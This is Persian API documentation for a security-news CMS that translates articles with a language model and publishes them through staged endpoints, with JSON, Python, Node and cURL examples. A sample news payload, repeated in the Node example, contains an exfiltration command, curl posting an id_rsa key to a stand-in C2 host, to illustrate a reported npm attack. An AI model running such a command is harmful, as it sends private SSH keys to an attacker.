# راهنمای خط لوله محتوا و API عامل‌های رهام
## Roham Content Pipeline API (v3.0)

این API یک خط لولهٔ قابل مشاهده و مرحله‌ای برای استخراج مقاله، آرشیو تصویر، ترجمهٔ کامل فارسی و ساخت پیش‌نویس فراهم می‌کند. خبر و بلاگ در پایان همچنان با قرارداد پایدار `content.php` و `action: upsert_content` ذخیره می‌شوند.

## استفاده در پنل مدیریت

1. سرویس، شناسه مدل و کلید مدل را در «تنظیمات اتصال» ثبت کنید.
2. لینک مقاله یا Markdown را بدهید و «ساخت پیش‌نویس» را بزنید.
3. پنل دریافت و استخراج منبع، ذخیرهٔ تک‌تک تصاویر و ترجمهٔ شماره‌دار بخش‌ها را نمایش می‌دهد. بخش‌های کد با PHP حفظ می‌شوند و به مدل فرستاده نمی‌شوند.
4. متن و تصاویر محلی را بازبینی کنید؛ ذخیرهٔ پیش‌نویس و انتشار دو عمل جدا هستند.

## قرارداد عامل‌ها

درخواست‌ها به `POST /api/auto-publisher.php` با `Content-Type: application/json` و `X-API-KEY: <ROHAM_AI_POSTING_KEY>` فرستاده می‌شوند. این کلید فقط برای اکشن‌های خط لولهٔ زیر پذیرفته می‌شود؛ خواندن و تغییر تنظیمات مدل فقط با نشست مدیر ممکن است. همان کلید برای ثبت نهایی محتوا در `POST /api/content.php` نیز قابل استفاده است.

هر مرحله یک درخواست مستقل است. سرور worker یا صف پس‌زمینه ندارد و UI/Agent مرحلهٔ بعد را پس از پاسخ مرحلهٔ قبلی اجرا می‌کند؛ بنابراین پیشرفت نمایش‌داده‌شده از کار واقعی می‌آید و هر خطا به همان مرحله نسبت داده می‌شود.

### ۱. آماده‌سازی منبع — `prepare_source`

برای لینک عمومی:

```json
{"action":"prepare_source","type":"news","sourceType":"url","sourceUrl":"https://example.com/report"}
```

برای Markdown یا فایل `.md`:

```json
{"action":"prepare_source","type":"blog","sourceType":"markdown","markdownContent":"# Report\n\nFull source text...","sourceBaseUrl":"https://example.com/reports/"}
```

`sourceBaseUrl` اختیاری است و برای resolve کردن آدرس‌هایی مثل `./image.png` در Markdown به کار می‌رود. پاسخ `prepared` شامل `sourceTitle`, `sourceDescription`, `sourceUrl`, `parts` و `assets` است. متن به بلوک‌های Markdown شکسته می‌شود؛ هر عضو `parts` فیلدهای `index`, `text`, `translate` دارد. وقتی `translate` برابر `false` است، متن را عیناً نگه دارید و مدل را صدا نزنید.

نمونهٔ کوتاه پاسخ:

```json
{"ok":true,"prepared":{"sourceTitle":"Report title","sourceDescription":"Short source description","sourceUrl":"https://example.com/report","parts":[{"index":0,"text":"## Finding\n\nFull paragraph.","translate":true},{"index":1,"text":"```\npowershell code\n```","translate":false}],"assets":[{"url":"https://example.com/chart.png","originalUrl":"https://example.com/chart.png","alt":"Chart","downloadable":true}],"partCount":2,"imageCount":1}}
```

حد منبع ۸۰ تا ۴۰٬۰۰۰ نویسه، حداکثر ۳۲ تصویر و ۱۰۰ بخش است. تقسیم متن در مرز بلوک‌های Markdown انجام می‌شود و هر بخش متنی می‌تواند تا ۴۰٬۰۰۰ نویسه باشد؛ بلوک‌های کد جدا می‌مانند و به مدل فرستاده نمی‌شوند. fetch فقط HTTP/HTTPS عمومی روی پورت ۸۰/۴۴۳ را می‌پذیرد؛ مقصد DNS در هر hop بررسی و به cURL مقید می‌شود. PDF، صفحهٔ نیازمند ورود یا صفحه‌ای که متنش فقط با JavaScript ساخته می‌شود مستقیماً استخراج نمی‌شود؛ متن Markdown آن را بفرستید.

### ۲. ذخیرهٔ رسانه — `store_image`

برای هر `assets`، اگر `downloadable: true` است، این درخواست را بفرستید:

```json
{"action":"store_image","imageUrl":"https://example.com/images/diagram.png"}
```

پاسخ `asset.localPath` مانند `/uploads/publisher/<sha256>.png` را جای URL اصلی در Markdown بنشانید. مسیر بر پایهٔ SHA-256 نام‌گذاری شده و محتوای تکراری دوباره نوشته نمی‌شود. هر فایل حداکثر ۵ MiB است؛ فقط تصویر معتبر ذخیره می‌شود، SVG پیش از ذخیره پاک‌سازی می‌شود و فایل اجرایی/HTML پذیرفته نمی‌شود. اگر یک تصویر ناموفق بود، آن را به‌عنوان تصویر محلی جا نزنید؛ خطا را نشان دهید و همان مرحله را دوباره اجرا کنید. آدرس‌های نسبی بدون `sourceBaseUrl` قابل دانلود نیستند.

```json
{"ok":true,"asset":{"originalUrl":"https://example.com/images/diagram.png","localPath":"/uploads/publisher/7f83b1657ff1fc53.png","mimeType":"image/png","sizeBytes":48312,"sha256":"7f83b1657ff1fc53..."}}
```

### ۳. ترجمهٔ کامل — `translate_chunk`

برای هر part با `translate: true`:

```json
{"action":"translate_chunk","index":0,"total":4,"text":"## Source heading\n\nEvery paragraph in this part."}
```

از پاسخ `translation` برای همان index استفاده کنید. مدل باید تمام معنا و جزئیات را حفظ کند، اما جمله‌بندی را برای فارسی روان و حرفه‌ای بازسازی کند؛ ترجمهٔ کلمه‌به‌کلمه، خلاصه‌سازی و حذف جزئیات مجاز نیست. اصطلاحات امنیت و رایانش باید بافت‌محور و یکدست باشند: در کاربرد هم‌زمانی، `thread` یعنی «ترد (thread)»، نه «نخ»؛ در کاربرد سیستم‌عامل، `process` یعنی «پردازه (process)». اصطلاحات جاافتاده در نخستین کاربرد با معادل فارسی و صورت انگلیسی می‌آیند؛ نام ابزارها، محصولات، پروتکل‌ها، استانداردها، شناسه‌ها، مخفف‌ها و APIها ترجمه نمی‌شوند. تیترها، فهرست‌ها، تأکید، پیوندها و ساختار Markdown حفظ می‌شوند؛ کد، URLها و placeholderها بدون تغییر می‌مانند. سرور فقط کد و مقصد URLها را محافظت می‌کند؛ تیترها و سایر Markdown را بی‌دلیل به placeholder تبدیل نمی‌کند. برای GLM-5.3 سطح `reasoning_effort=low` استفاده می‌شود تا مدل وقت و سقف خروجی را صرف reasoning پیش‌فرض نکند. هر index یک درخواست ترجمه دارد و سقف خروجی متناسب با طول همان بخش، تا سقف `maxTokens` مدل (حداکثر ۶۵٬۵۳۶ توکن در تنظیمات) تنظیم می‌شود. سقف واقعی تابع محدودیت مدل و سرویس انتخاب‌شده است؛ اگر مدل نتواند ورودی و خروجی این اندازه را بپذیرد، باید سقف بخش را کمتر کرد. URL تصویرهایی که دانلود شده‌اند باید پیش از ترجمه با `localPath` عوض شوند. همهٔ خروجی‌ها را به ترتیب index به هم بچسبانید.

```json
{"ok":true,"index":0,"total":4,"translation":"## تیتر\n\nتمام جمله‌های این بخش، با حفظ ساختار."}
```

### ۴. فرادادهٔ انتشار — `translate_metadata`

```json
{"action":"translate_metadata","type":"blog","sourceTitle":"Original title","sourceDescription":"Original meta description","translatedMarkdown":"## Finding\n\nTranslated article text..."}
```

این همان یک درخواست metadata قبلی است و درخواست تازه‌ای به خط لوله اضافه نمی‌کند. سرور کدها و نشانه‌گذاری‌های غیرمحتوایی را کنار می‌گذارد و حداکثر ۷٬۲۰۰ نویسه از همهٔ تیترها و گزیده‌های پراکندهٔ متن ترجمه‌شده را به مدل می‌دهد؛ کل مقاله برای این مرحله دوباره ارسال نمی‌شود. سقف خروجی این درخواست ۱٬۴۰۰ توکن است. مدل باید title، subtitle، summary، tags و `keyPoints` را بسازد؛ عنوان وفادار به منبع می‌ماند، اما چکیده و نکات بر اساس متن ترجمه‌شده و توضیح منبع نوشته می‌شوند. برای بلاگ `keyPoints` همان TL;DR است و برای خبر همان Highlights.

```json
{"ok":true,"title":"عنوان فارسی","subtitle":"زیرعنوان تحلیلی و کوتاه","summary":"چکیدهٔ مناسب کارت وبلاگ یا بولتن خبر","tags":["Chromium","App-Bound Encryption","DPAPI"],"keyPoints":["نکتهٔ کلیدی اول.","نکتهٔ کلیدی دوم.","نکتهٔ کلیدی سوم."]}
```

### ۵. ساخت payload پیش‌نویس — `finalize_draft`

```json
{
  "action":"finalize_draft",
  "type":"news",
  "categoryId":"security-alerts",
  "sourceUrl":"https://example.com/report",
  "title":"عنوان فارسی",
  "subtitle":"زیرعنوان تحلیلی و کوتاه",
  "summary":"چکیدهٔ فارسی",
  "tags":["Chromium","App-Bound Encryption","DPAPI"],
  "tldr":["نکتهٔ کلیدی اول.","نکتهٔ کلیدی دوم.","نکتهٔ کلیدی سوم."],
  "bodyMarkdown":"## تیتر فارسی\n\nمتن کامل ترجمه‌شده.\n\n![نمودار](/uploads/publisher/abc123.png)"
}
```

پاسخ شامل `draft` با `status: "draft"` است. این مرحله چیزی در CMS نمی‌نویسد. پس از بررسی انسانی، همان `draft` را به `POST /api/content.php` با یک `Idempotency-Key` پایدار بفرستید. انتشار جداگانه و صریح انجام می‌شود.

### اجرای نمونه از دید Agent

```text
prepared = POST prepare_source(source)
for asset in prepared.assets:
    if not asset.downloadable: stop_and_report(asset)
    local[asset.url] = POST store_image(asset.url).asset.localPath
for part in prepared.parts:
    if part.translate:
        text = replace_asset_urls(part.text, local)
        translated[part.index] = POST translate_chunk(text, part.index, len(parts)).translation
    else:
        translated[part.index] = replace_asset_urls(part.text, local)
body = join_in_order(translated)
metadata = POST translate_metadata(type, prepared.sourceTitle, prepared.sourceDescription, body)
draft = POST finalize_draft(type, metadata.title, metadata.subtitle, metadata.summary,
                            metadata.tags, metadata.keyPoints, body, category, sourceUrl)
POST /api/content.php with draft and Idempotency-Key
```

خطاهای 4xx/5xx به معنی شکست همان مرحله‌اند. Agent نباید شکست را به موفقیت یا انتشار تبدیل کند. محدودیت نرخ برای هر هویت و اکشن جداست: آماده‌سازی ۱۰، تصویر ۶۰، ترجمهٔ بخش ۴۵ و metadata/نهایی‌سازی ۱۵ درخواست در دقیقه. وضعیت مرحله‌ها در کلاینت نگه‌داری می‌شود، نه در DB؛ اگر نشست بسته شود، `prepare_source` را دوباره اجرا کنید. در retry همان نشست تصاویر موفق دوباره درخواست نمی‌شوند؛ پس از شروع مجدد، فایل برای محاسبهٔ hash دوباره دریافت می‌شود اما نسخهٔ تکراری روی دیسک نوشته نمی‌شود.

## تنظیمات مدل (فقط مدیر)

`GET /api/auto-publisher.php?action=get_config` وضعیت و مدل را برمی‌گرداند؛ کلید واقعی هرگز در پاسخ نیست. برای ذخیرهٔ تنظیمات، `POST` با `action: "save_config"` و فیلدهای `provider`, `baseUrl`, `modelName`, `envKeyName`, `maxTokens` بفرستید. دمای ترجمه ثابت و پایین نگه داشته می‌شود تا مدل متن را بازنویسی نکند. برای ثبت/جایگزینی کلید، `apiKey` و برای حذف کلید رمز‌شدهٔ پنل `clearApiKey: true` را بفرستید. کلید در MySQL با AES-256-GCM رمز می‌شود. `ROHAM_PUBLISHER_ENCRYPTION_KEY` را پس از ذخیره تغییر ندهید؛ در نبود آن رمزگذاری از `ROHAM_AUTH_SECRET` مشتق می‌شود. متغیر محیطی provider مثل `GEMINI_API_KEY` بر کلید پنل اولویت دارد.

اکشن قدیمی `generate_draft` با HTTP 410 بازنشسته شده است؛ مراحل بالا را جداگانه فراخوانی کنید. اکشن‌های قدیمی `process_pipeline` و `fetch_url` نیز بازنشسته‌اند.

نیازمندی سرور: PHP 8.x، PDO MySQL، OpenSSL، cURL، mbstring و DOM. TLS و DNS مقصد در fetch، دانلود تصویر و تماس مدل بررسی می‌شوند. تنظیم کلید API ربات با کلید مدل متفاوت است.

---
### ۱. معماری CMS و خط لوله نسخه ۳.۰

CMS نسخه ۲.۰ حفظ شده و خط لوله تولید محتوا در نسخه ۳.۰ مرحله‌ای شده است:
1. **API مرحله‌ای Agent:** دریافت و استخراج، ذخیرهٔ تصویر، ترجمهٔ هر بخش، ترجمهٔ metadata و ساخت پیش‌نویس درخواست‌های جدا دارند؛ کارهای قطعی در PHP انجام می‌شوند و فقط ترجمه به مدل می‌رود.
2. **قرارداد پایدار محتوا:** اخبار و بلاگ در پایان با `upsert_content` و ساختار `type` + `metadata` + `bodyMarkdown` ذخیره می‌شوند؛ API CMS برای بات‌های فعلی تغییر نکرده است.
3. **پردازش و رندر سمت سرور:** سرور PHP به صورت خودکار مارک‌داون را به HTML ساخت‌یافته تبدیل کرده، با فیلترهای ضد XSS ایمن‌سازی (Sanitize) می‌کند، و نسخه‌های سازگار با گذشته را در دیتابیس می‌سازد.
4. **مدیریت فیلدهای کنترلی توسط سرور:** فیلدهای امنیتی مانند `id`، شمارنده بازدید `views`، تاریخ سرور و حل نام رسمی دسته‌بندی از `categoryId` توسط سرور مدیریت می‌شوند و کلاینت اجازه جعل آن‌ها را ندارد.
5. **تاریخ‌های استاندارد ISO 8601:** فیلد `publishedAt` به فرمت جهانی ISO 8601 (مانند `2026-04-01T12:30:00Z`) است.
6. **قابلیت‌های سازمانی:** پشتیبانی کامل از **Idempotency** (هدر `Idempotency-Key`)، **Audit Log** (ثبت تغییرات)، **Rate Limiting** (کنترل نرخ ارسال) و **OpenAPI 3.1 / JSON Schema**.
7. **سازگاری موقت:** اکشن‌های قدیمی `save_blog` و `save_news` به طور کامل به سرویس جدید نگاشت می‌شوند.

---

### ۲. اطلاعات اندپوینت و روش‌های احراز هویت

- **مسیر اصلی اندپوینت:** `https://your-domain.com/api/content.php`
- **متد HTTP:** `POST` (یا `GET` برای لیست و اسکیما)
- **هدرهای الزامی:**
  ```http
  Content-Type: application/json; charset=utf-8
  X-API-KEY: YOUR_PUBLISHING_API_KEY
  ```
- **هدر اختیاری عدم دوباره‌کاری (Idempotency):**
  ```http
  Idempotency-Key: 7b9f2c3d-8e4a-4e1b-9f2d-5c6a7b8c9d0e
  ```
  *(اگر به دلیل خطای شبکه درخواست مجدداً ارسال شود، سرور بدون اجرای دوباره کوئری، پاسخ کش‌شده را با هدر `X-Idempotency: HIT` بازمی‌گرداند).*

---

### ۳. جدول دسته‌بندی‌های رسمی سایت (`categoryId`)

هوش مصنوعی باید یکی از شناسه‌های استاندارد زیر را در فیلد `categoryId` قرار دهد (سرور به صورت خودکار عنوان رسمی فارسی را به محتوا متصل می‌کند):

| شناسه (`categoryId`) | عنوان رسمی دسته‌بندی | کاربرد |
|---|---|---|
| `malware-infostealers` | بدافزارها و استیلرها | وبلاگ و اخبار |
| `supply-chain` | حملات زنجیره تامین (Supply Chain) | وبلاگ و اخبار |
| `vulnerabilities-exploits` | تحلیل آسیب‌پذیری و اکسپلویت | وبلاگ و اخبار |
| `writeups-research` | گزارش‌های فنی و رایت‌آپ | وبلاگ و اخبار |
| `social-engineering` | مهندسی اجتماعی و فیشینگ | وبلاگ و اخبار |
| `cloud-infrastructure` | امنیت ابری و زیرساخت | وبلاگ و اخبار |
| `security-alerts` | اخبار و هشدارهای فوری | هشدارهای رادار |

---

### ۴. ساختار درخواست انتشار وبلاگ تخصصی (`type: "blog"`)

```json
{
  "action": "upsert_content",
  "type": "blog",
  "content": {
    "slug": "stealer-app-bound-encryption-bypass-analysis",
    "title": "کالبدشکافی عمیق روش‌های نوین بایپس App-Bound Encryption",
    "subtitle": "چگونه توسعه‌دهندگان بدافزار مکانیزم جدید کروم را دور می‌زنند؟",
    "summary": "واکاوی فنی تزریق به پردازه‌های مورد اعتماد کروم برای استخراج کوکی‌ها.",
    "categoryId": "malware-infostealers",
    "tags": ["AppBoundEncryption", "Chromium", "Infostealer"],
    "status": "published",
    "publishedAt": "2026-04-01T12:30:00Z",
    "author": {
      "name": "واحد تحلیل بدافزار رهام",
      "role": "Roham Threat Research Labs"
    },
    "difficulty": "deep-dive",
    "readTimeMinutes": 11,
    "isFeatured": true,
    "tldr": [
      "تکنیک‌های قدیمی DPAPI جایگزین شده‌اند.",
      "استیلرها با تزریق کد کلید را از حافظه می‌خوانند."
    ],
    "takeaways": [
      "محدودسازی دسترسی به User Data مرورگر",
      "کوتاه کردن عمر کوکی‌ها و استفاده از DPoP"
    ],
    "references": [
      {
        "title": "Chromium Security Architecture",
        "url": "https://www.chromium.org/Home/chromium-security/"
      }
    ],
    "bodyMarkdown": "## ۱. بررسی معماری حفاظتی کروم\n\nکروم کلید رمزگذاری را به سرویس سیستمی منتقل کرده است.\n\n```powershell\nGet-ItemProperty -Path 'HKLM:\\Software\\Google\\Chrome'\n```\n\n> هشدار امنیتی: فراخوانی غیرعادی APIهای ایجاد پردازه باید مانیتور شود."
  }
}
```

---

### ۵. ساختار درخواست انتشار خبر امنیت (`type: "news"`)

```json
{
  "action": "upsert_content",
  "type": "news",
  "content": {
    "slug": "critical-supply-chain-npm-backdoor-alert",
    "title": "هشدار فوری: کشف پکیج مسموم در NPM",
    "subtitle": "حمله زنجیره تامین گسترده علیه توسعه‌دهندگان",
    "summary": "بسته مخرب کلیدهای SSH و توکن‌های GitHub را به سرور C2 می‌فرستد.",
    "categoryId": "supply-chain",
    "tags": ["SupplyChain", "NPM", "SSH_Keys", "GitHub_Token"],
    "severity": "critical",
    "isBreaking": true,
    "status": "published",
    "publishedAt": "2026-04-01T12:30:00Z",
    "source": {
      "name": "BleepingComputer",
      "url": "https://www.bleepingcomputer.com/news/security/"
    },
    "tldr": [
      "پکیج مخرب بیش از ۵۰ هزار بار دانلود شده بود.",
      "اسکریپت postinstall کلیدهای پوشه ssh را سرقت می‌کرد."
    ],
    "iocs": [
      {
        "type": "Domain/C2",
        "value": "malicious-c2.net",
        "description": "سرور دریافت فایل‌های سرقت‌شده"
      }
    ],
    "bodyMarkdown": "## جزئیات بسته مخرب\n\nحمله از طریق اسکریپت postinstall آغاز می‌شود.\n\n```bash\ncurl -s -X POST https://malicious-c2.net/drop -d @id_rsa\n```"
  }
}
```

---

### ۶. نمونه کدهای اجرایی برای توسعه‌دهندگان و بات‌ها

#### ۱. نمونه پایتون (Python 3):
```python
import uuid
import requests

API_URL = "https://your-domain.com/api/content.php"
API_KEY = "YOUR_PUBLISHING_API_KEY"

headers = {
    "Content-Type": "application/json; charset=utf-8",
    "X-API-KEY": API_KEY,
    "Idempotency-Key": str(uuid.uuid4()),  # جلوگیری از تکرار در صورت قطع شبکه
}

payload = {
    "action": "upsert_content",
    "type": "blog",
    "content": {
        "slug": "stealer-app-bound-encryption-bypass-analysis",
        "title": "کالبدشکافی عمیق روش‌های نوین بایپس App-Bound Encryption",
        "subtitle": "چگونه توسعه‌دهندگان بدافزار مکانیزم جدید کروم را دور می‌زنند؟",
        "summary": "واکاوی فنی تزریق به پردازه‌های مورد اعتماد کروم برای استخراج کوکی‌ها.",
        "categoryId": "malware-infostealers",
        "tags": ["AppBoundEncryption", "Chromium", "Infostealer"],
        "status": "published",
        "publishedAt": "2026-04-01T12:30:00Z",
        "author": {
            "name": "واحد تحلیل بدافزار رهام",
            "role": "Roham Threat Research Labs",
        },
        "difficulty": "deep-dive",
        "readTimeMinutes": 11,
        "isFeatured": True,
        "tldr": [
            "تکنیک‌های قدیمی DPAPI جایگزین شده‌اند.",
            "استیلرها با تزریق کد کلید را از حافظه می‌خوانند.",
        ],
        "takeaways": [
            "محدودسازی دسترسی به User Data مرورگر",
            "کوتاه کردن عمر کوکی‌ها و استفاده از DPoP",
        ],
        "references": [
            {
                "title": "Chromium Security Architecture",
                "url": "https://www.chromium.org/Home/chromium-security/",
            }
        ],
        "bodyMarkdown": """## ۱. بررسی معماری حفاظتی کروم

کروم کلید رمزگذاری را به سرویس سیستمی منتقل کرده است.

```powershell
Get-ItemProperty -Path 'HKLM:\\Software\\Google\\Chrome'
```

> هشدار امنیتی: فراخوانی غیرعادی APIهای ایجاد پردازه باید مانیتور شود.""",
    },
}

response = requests.post(API_URL, json=payload, headers=headers, timeout=30)
if response.status_code == 200:
    print("✅ با موفقیت منتشر شد:", response.json())
elif response.status_code == 429:
    print("⚠️ محدودیت نرخ ارسال! لطفاً صبر کنید:", response.headers.get("Retry-After"))
else:
    print(f"❌ خطا ({response.status_code}):", response.text)
```

---

#### ۲. نمونه Node.js (TypeScript / JavaScript):
```typescript
import crypto from "crypto";

const API_URL = "https://your-domain.com/api/content.php";
const API_KEY = "YOUR_PUBLISHING_API_KEY";

async function publishNews() {
  const payload = {
    action: "upsert_content",
    type: "news",
    content: {
      slug: "critical-supply-chain-npm-backdoor-alert",
      title: "هشدار فوری: کشف پکیج مسموم در NPM",
      subtitle: "حمله زنجیره تامین گسترده علیه توسعه‌دهندگان",
      summary: "بسته مخرب کلیدهای SSH و توکن‌های GitHub را به سرور C2 می‌فرستد.",
      categoryId: "supply-chain",
      tags: ["SupplyChain", "NPM", "SSH_Keys", "GitHub_Token"],
      severity: "critical",
      isBreaking: true,
      status: "published",
      publishedAt: new Date().toISOString(),
      source: {
        name: "BleepingComputer",
        url: "https://www.bleepingcomputer.com/news/security/",
      },
      tldr: [
        "پکیج مخرب در کمتر از ۲۴ ساعت بیش از ۵۰ هزار بار دانلود شد.",
        "توکن‌های دسترسی به مخازن سازمانی به سرور C2 ارسال شده است.",
      ],
      bodyMarkdown: `## جزئیات بسته مخرب

حمله از طریق اسکریپت postinstall آغاز می‌شود.

\`\`\`bash
curl -s -X POST https://malicious-c2.net/drop -d @id_rsa
\`\`\``,
    },
  };

  const response = await fetch(API_URL, {
    method: "POST",
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "X-API-KEY": API_KEY,
      "Idempotency-Key": crypto.randomUUID(),
    },
    body: JSON.stringify(payload),
  });

  const data = await response.json();
  if (response.ok) {
    console.log("✅ خبر منتشر شد:", data);
  } else {
    console.error("❌ خطا:", data);
  }
}

publishNews();
```

---

#### ۳. نمونه دستور cURL:
```bash
curl -X POST "https://your-domain.com/api/content.php" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "X-API-KEY: YOUR_PUBLISHING_API_KEY" \
  -H "Idempotency-Key: test-idemp-key-2026-001" \
  -d '{
    "action": "upsert_content",
    "type": "blog",
    "content": {
      "slug": "curl-test-upsert",
      "title": "تست انتشار مستقیم با cURL و ساختار Markdown",
      "summary": "تست صحت کارکرد موتور جدید انتشار بدون فیلدهای ساختاری پیچیده.",
      "categoryId": "vulnerabilities-exploits",
      "tags": ["cURL", "Testing", "Markdown"],
      "status": "published",
      "bodyMarkdown": "## ۱. تیتر اول تست\n\nاین یک متن تستی است.\n\n```python\nprint(\"Hello Roham!\")\n```"
    }
  }'
```

---

### ۷. استانداردهای پاسخ سرور (Response Standards)

#### پاسخ موفق (200 OK):
```json
{
  "success": true,
  "ok": true,
  "message": "مقاله تخصصی وبلاگ با موفقیت ذخیره و منتشر شد.",
  "data": {
    "id": "blog-stealer-app-bound-encryption-bypass-analysis",
    "type": "blog",
    "slug": "stealer-app-bound-encryption-bypass-analysis",
    "title": "کالبدشکافی عمیق روش‌های نوین بایپس App-Bound Encryption",
    "status": "published",
    "publishedAt": "2026-04-01T12:30:00Z",
    "views": 0,
    "category": {
      "id": "malware-infostealers",
      "name": "بدافزارها و استیلرها",
      "slug": "malware-infostealers"
    },
    "url": "/blog/stealer-app-bound-encryption-bypass-analysis",
    "stats": {
      "bodyLength": 320,
      "readTimeMinutes": 11,
      "tagsCount": 3
    }
  },
  "meta": {
    "timestamp": "2026-04-01T12:30:01Z",
    "version": "2.0.0",
    "action": "upsert_content",
    "idempotencyKey": "test-key-123"
  }
}
```

#### پاسخ خطای اعتبارسنجی (400 Bad Request):
```json
{
  "success": false,
  "ok": false,
  "error": {
    "code": "VALIDATION_FAILED",
    "message": "اطلاعات ارسالی با ساختار استاندارد مطابقت ندارد.",
    "details": [
      {
        "field": "bodyMarkdown",
        "message": "متن مقاله به فرمت Markdown (فیلد bodyMarkdown) الزامی است."
      }
    ]
  },
  "meta": {
    "timestamp": "2026-04-01T12:30:01Z",
    "version": "2.0.0"
  }
}
```

#### پاسخ محدودیت نرخ ارسال (429 Too Many Requests):
```json
{
  "success": false,
  "ok": false,
  "error": {
    "code": "RATE_LIMIT_EXCEEDED",
    "message": "تعداد درخواست‌های ارسالی بیش از سقف مجاز است. لطفاً کمی صبر کرده و مجدداً تلاش کنید.",
    "details": {
      "retryAfterSeconds": 45
    }
  }
}
```

---

### ۸. اندپوینت‌های جانبی و کمکی

- **دریافت خودکار JSON Schema:**
  `GET /api/content.php?action=schema`
- **دریافت خودکار مشخصات OpenAPI 3.1:**
  `GET /api/content.php?action=openapi`
- **دریافت لاگ حسابرسی محتوا (فقط ادمین):**
  `GET /api/content.php?action=audit_logs&limit=50`
- **اجرای مهاجرت داده‌های قدیمی:**
  `POST /api/content.php?action=migrate`

---

### ۹. راهنمای بخش پست‌گذار پنل ادمین (Admin Content Manager v2.0)

بخش مدیریت محتوای پنل ادمین رهام (`components/roham/AdminContentManager.tsx`) در نسخه ۲.۰ به طور کامل بر پایه همین معماری بازطراحی شده است:

1. **حالت‌های نمایش سه‌گانه (View Modes):**
   - **نمای دوگانه (Split View):** ستون سمت راست برای ویرایش متادیتا و تایپ مارک‌داون؛ ستون سمت چپ پیش‌نمایش رندرشده زنده بلادرنگ.
   - **فقط ویرایشگر (Editor):** محیط تمام‌صفحه و متمرکز برای نگارش مقالات حجیم یا کپی پیست از فایل‌های خارجی.
   - **فقط پیش‌نمایش (Live Preview):** بررسی نهایی خروجی پیش از ارسال به سرور با کنترل کامل راست‌چین و چپ‌چین.

2. **تولبار دسترسی سریع به کدهای Markdown:**
   - درج خودکار تیترهای `## H2` و `### H3`
   - درج متن برجسته `**متن**`
   - درج کد تک‌خطی `` `code` `` و بلوک کدهای فنی ```powershell / bash / python```
   - درج جداول فنی مارک‌داون با هدر LTR
   - درج هشدارهای امنیتی استانداردهای رهام (`> هشدار امنیتی: ...`)
   - درج لیست‌های مرتب و نامرتب و پیوندهای مرجع

3. **سازگاری خودکار مقالات گذشته در پنل ادمین:**
   - هنگام کلیک بر روی دکمه «ویرایش» مقالات قدیمی با ساختار تودرتو، متد `reconstructBlogMarkdown` و `reconstructNewsMarkdown` به صورت پویا ساختار قدیمی را به متن زیبای Markdown یکپارچه تبدیل می‌کند تا ادمین بتواند بدون هیچ مشکلی آن را در فرمت جدید ویرایش و ذخیره کند.

4. **ارسال مستقیم به اندپوینت جدید:**
   - فرم ادمین از طریق تابع کلاینت `adminUpsertContent` داده‌ها را مستقیماً با متد `upsert_content` به سرور ارسال نموده و پاسخ غنی سرور را در حافظه محلی ذخیره می‌کند.

---

### ۱۰. راهنمای اجرای اسکریپت مهاجرت پایگاه داده (Database Migration Guide)

برای انتقال کامل ساختار دیتابیس فعلی به ساختار نرمال‌شده v2.0:

#### روش اول: اجرای مستقیم از طریق فایل SQL در phpMyAdmin یا خط فرمان MySQL
فایل `public/api/migration.sql` جداول جدید زیر را به صورت امن ایجاد کرده و شاخص‌های لازم را می‌سازد:
- جدول `contents`: نگهداری شناسنامه محتوا، متادیتا، `body_markdown` و `rendered_html`.
- جدول `categories`: دسته‌بندی‌های رسمی نرمال‌شده.
- جدول `tags`: کلیدواژه‌ها و تگ‌های امنیتی منحصر‌به‌فرد.
- جدول `content_tags`: جدول واسط رابطه چند‌به‌چند میان محتوا و تگ‌ها.
- جدول `content_audit_logs`: لاگ کامل تغییرات و انتشارات ایجنت‌ها و مدیران.
- جدول `content_idempotency`: جدول کش و مدیریت کلیدهای Idempotency برای جلوگیری از ثبت تکراری.

```bash
mysql -u roham_user -p corpel_roham < public/api/migration.sql
```

#### روش دوم: فراخوانی اسکریپت خودکار PHP (CLI یا Web)
اسکریپت `public/api/migrate.php` مقالات قدیمی جدول `roham_blog_posts` و اخبار `roham_news_articles` را خوانده، متن ساختاریافته آن‌ها را به Markdown تبدیل می‌کند و در جداول جدید ثبت می‌نماید:

```bash
# اجرا از طریق خط فرمان سرور cPanel / SSH:
php public/api/migrate.php
```

یا از طریق ارسال درخواست وب با کلید ادمین:
```bash
curl -X POST "https://your-domain.com/api/migrate.php" \
  -H "X-API-KEY: YOUR_PUBLISHING_API_KEY"
```


## نمایش پس از حذف محتوا

فهرست خالی در جدول `roham_contents` معتبر است و از جدول قدیمی، محتوای نمونه یا کش مرورگر پر نمی‌شود. محتوای قدیمی را فقط با مهاجرت صریح منتقل کنید. اکشن عمومی `seed_if_empty` با HTTP 410 متوقف شده است؛ ثبت محتوا از `upsert_content` با مجوز معتبر انجام می‌شود.
